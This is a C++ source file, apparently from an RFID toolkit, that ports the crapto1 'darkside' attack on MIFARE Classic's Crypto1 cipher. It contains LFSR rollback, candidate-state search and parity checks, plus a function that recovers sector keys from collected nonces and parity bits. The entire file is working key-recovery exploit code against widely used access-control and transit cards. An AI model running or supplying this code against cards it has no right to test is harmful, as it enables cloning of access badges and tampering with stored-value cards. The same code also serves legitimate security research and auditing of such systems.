// MIFARE Classic darkside (common-prefix) Crypto1 key recovery -- see darkside.h.
//
// The recovery math is ported, byte-identical in behaviour, from crapto1 by
// bla <blapost@gmail.com> (Copyright (C) 2008 bla), licensed GPLv2-or-later, as shipped in
// the nfc-tools/mfoc source. Only the common-prefix ("dark side") path is included
// (lfsr_prefix_ks + check_pfx_parity + lfsr_common_prefix + the rollback helpers). The
// portable C filter()/parity() are used (no x86 asm, no GCC-constructor LUT) so this builds
// the same on MSVC and MinGW. Everything lives in an anonymous namespace (internal linkage)
// so the Crypto1 primitives cannot clash with the separate mfkey32_lowmem translation unit,
// which defines its own copies.

#include "signal/darkside_fox.h"
#include <cstdlib>

namespace onyx {
namespace {

#define LF_POLY_ODD  (0x29CE5C)
#define LF_POLY_EVEN (0x870804)
#define DS_BIT(x, n)   ((x) >> (n) & 1)
#define DS_BEBIT(x, n) DS_BIT(x, (n) ^ 24)

struct Crypto1State {
    uint32_t odd, even;
};

static inline int parity(uint32_t x) {
    x ^= x >> 16;
    x ^= x >> 8;
    x ^= x >> 4;
    return DS_BIT(0x6996, x & 0xf);
}

static inline int filter(uint32_t const x) {
    uint32_t f;
    f = 0xf22c0 >> (x & 0xf) & 16;
    f |= 0x6c9c0 >> (x >> 4 & 0xf) & 8;
    f |= 0x3c8b0 >> (x >> 8 & 0xf) & 4;
    f |= 0x1e458 >> (x >> 12 & 0xf) & 2;
    f |= 0x0d938 >> (x >> 16 & 0xf) & 1;
    return DS_BIT(0xEC57E80A, f);
}

static void crypto1_get_lfsr(struct Crypto1State* state, uint64_t* lfsr) {
    int i;
    for(*lfsr = 0, i = 23; i >= 0; --i) {
        *lfsr = *lfsr << 1 | DS_BIT(state->odd, i ^ 3);
        *lfsr = *lfsr << 1 | DS_BIT(state->even, i ^ 3);
    }
}

static uint8_t lfsr_rollback_bit(struct Crypto1State* s, uint32_t in, int fb) {
    int out;
    uint8_t ret;
    s->odd &= 0xffffff;
    s->odd ^= (s->odd ^= s->even, s->even ^= s->odd);
    out = s->even & 1;
    out ^= LF_POLY_EVEN & (s->even >>= 1);
    out ^= LF_POLY_ODD & s->odd;
    out ^= !!in;
    out ^= (ret = filter(s->odd)) & !!fb;
    s->even |= parity(out) << 23;
    return ret;
}

static uint32_t lfsr_rollback_word(struct Crypto1State* s, uint32_t in, int fb) {
    int i;
    uint32_t ret = 0;
    for(i = 31; i >= 0; --i)
        ret |= lfsr_rollback_bit(s, DS_BEBIT(in, i), fb) << (i ^ 24);
    return ret;
}

static uint32_t fastfwd[2][8] = {
    {0, 0x4BC53, 0xECB1, 0x450E2, 0x25E29, 0x6E27A, 0x2B298, 0x60ECB},
    {0, 0x1D962, 0x4BC53, 0x56531, 0xECB1, 0x135D3, 0x450E2, 0x58980}};

static uint32_t* lfsr_prefix_ks(uint8_t ks[8], int isodd) {
    uint32_t c, entry;
    uint32_t* candidates = (uint32_t*)malloc(4 << 21);
    int i, size = (1 << 21) - 1;
    if(!candidates) return 0;
    for(i = 0; i <= size; ++i) candidates[i] = i;
    for(c = 0; c < 8; ++c)
        for(i = 0; i <= size; ++i) {
            entry = candidates[i] ^ fastfwd[isodd][c];
            if(filter(entry >> 1) != DS_BIT(ks[c], isodd) ||
               filter(entry) != DS_BIT(ks[c], isodd + 2))
                candidates[i--] = candidates[size--];
        }
    candidates[size + 1] = -1;
    return candidates;
}

static struct Crypto1State* check_pfx_parity(uint32_t prefix, uint32_t rresp, uint8_t parities[8][8],
                                             uint32_t odd, uint32_t even, struct Crypto1State* sl) {
    uint32_t ks1, nr, ks2, rr, ks3, c, good = 1;
    for(c = 0; good && c < 8; ++c) {
        sl->odd = odd ^ fastfwd[1][c];
        sl->even = even ^ fastfwd[0][c];
        lfsr_rollback_bit(sl, 0, 0);
        lfsr_rollback_bit(sl, 0, 0);
        ks3 = lfsr_rollback_bit(sl, 0, 0);
        ks2 = lfsr_rollback_word(sl, 0, 0);
        ks1 = lfsr_rollback_word(sl, prefix | c << 5, 1);
        nr = ks1 ^ (prefix | c << 5);
        rr = ks2 ^ rresp;
        good &= parity(nr & 0x000000ff) ^ parities[c][3] ^ DS_BIT(ks2, 24);
        good &= parity(rr & 0xff000000) ^ parities[c][4] ^ DS_BIT(ks2, 16);
        good &= parity(rr & 0x00ff0000) ^ parities[c][5] ^ DS_BIT(ks2, 8);
        good &= parity(rr & 0x0000ff00) ^ parities[c][6] ^ DS_BIT(ks2, 0);
        good &= parity(rr & 0x000000ff) ^ parities[c][7] ^ ks3;
    }
    return sl + good;
}

static struct Crypto1State* lfsr_common_prefix(uint32_t pfx, uint32_t rr, uint8_t ks[8],
                                               uint8_t par[8][8]) {
    struct Crypto1State *statelist, *s;
    uint32_t *odd, *even, *o, *e, top;
    odd = lfsr_prefix_ks(ks, 1);
    even = lfsr_prefix_ks(ks, 0);
    s = statelist = (struct Crypto1State*)malloc((sizeof *statelist) << 20);
    if(!s || !odd || !even) {
        free(odd);
        free(even);
        free(statelist);
        return 0;
    }
    for(o = odd; *o + 1; ++o)
        for(e = even; *e + 1; ++e)
            for(top = 0; top < 64; ++top) {
                *o += 1 << 21;
                *e += (!(top & 7) + 1) << 21;
                s = check_pfx_parity(pfx, rr, par, *o, *e, s);
            }
    s->odd = s->even = 0;
    free(odd);
    free(even);
    return statelist;
}

} // namespace (anonymous)

int darkside_recover_fox(uint32_t uid, uint32_t nt, uint32_t nr,
                     uint64_t par_info, uint64_t ks_info,
                     uint64_t* out, int max) {
    if(!out || max <= 0) return 0;
    uint8_t ks3x[8];
    uint8_t par[8][8];
    // The low 3 significant bits of the reader nonce are the ones varied during collection.
    nr &= 0xffffff1f;
    for(int pos = 0; pos < 8; pos++) {
        ks3x[7 - pos] = (uint8_t)((ks_info >> (pos * 8)) & 0x0f);
        uint8_t bt = (uint8_t)((par_info >> (pos * 8)) & 0xff);
        for(int i = 0; i < 8; i++)
            par[7 - pos][i] = (bt >> i) & 0x01;
    }
    struct Crypto1State* sl = lfsr_common_prefix(nr, 0, ks3x, par);
    if(!sl) return 0;
    int n = 0;
    for(int i = 0; (sl[i].odd | sl[i].even); i++) {
        lfsr_rollback_word(&sl[i], uid ^ nt, 0);
        uint64_t key;
        crypto1_get_lfsr(&sl[i], &key);
        bool dup = false;
        for(int j = 0; j < n; j++)
            if(out[j] == key) { dup = true; break; }
        if(!dup && n < max) out[n++] = key;
    }
    free(sl);
    return n;
}

} // namespace onyx
